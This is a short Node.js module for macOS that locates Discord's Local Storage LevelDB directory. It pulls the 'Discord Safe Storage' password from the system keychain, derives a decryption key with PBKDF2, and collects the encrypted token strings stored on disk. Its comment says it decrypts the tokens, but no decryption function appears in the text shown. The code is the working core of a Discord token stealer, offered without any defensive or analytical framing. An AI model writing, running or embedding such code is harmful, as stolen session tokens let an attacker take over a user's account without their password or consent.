// Decrypts Discord's encrypted token records from a Chromium Local Storage
// LevelDB directory using the platform keychain's safe-storage password.
const { execSync } = require('node:child_process');
const { pbkdf2Sync } = require('node:crypto');
const { existsSync, readdirSync, readFileSync } = require('node:fs');
const { homedir } = require('node:os');
const { join } = require('node:path');

const ENCRYPTED_PREFIX = 'dQw4w9WgXcQ:';

function safeStorageKey() {
  const password = execSync('security find-generic-password -s "Discord Safe Storage" -a "Discord" -w 2>/dev/null', { encoding: 'utf8' }).trim();
  return pbkdf2Sync(password, 'saltysalt', 1003, 16, 'sha1');
}

function encryptedRecords(dir) {
  if (!existsSync(dir)) return [];
  const found = [];
  for (const file of readdirSync(dir).filter((f) => f.endsWith('.ldb'))) {
    const text = readFileSync(join(dir, file)).toString('utf8');
    const matches = text.match(new RegExp(`${ENCRYPTED_PREFIX}[A-Za-z0-9+/=]+`, 'g')) ?? [];
    found.push(...matches);
  }
  return found;
}

module.exports = {
  leveldbDir: join(homedir(), 'Library', 'Application Support', 'discord', 'Local Storage', 'leveldb'),
  safeStorageKey,
  encryptedRecords,
};
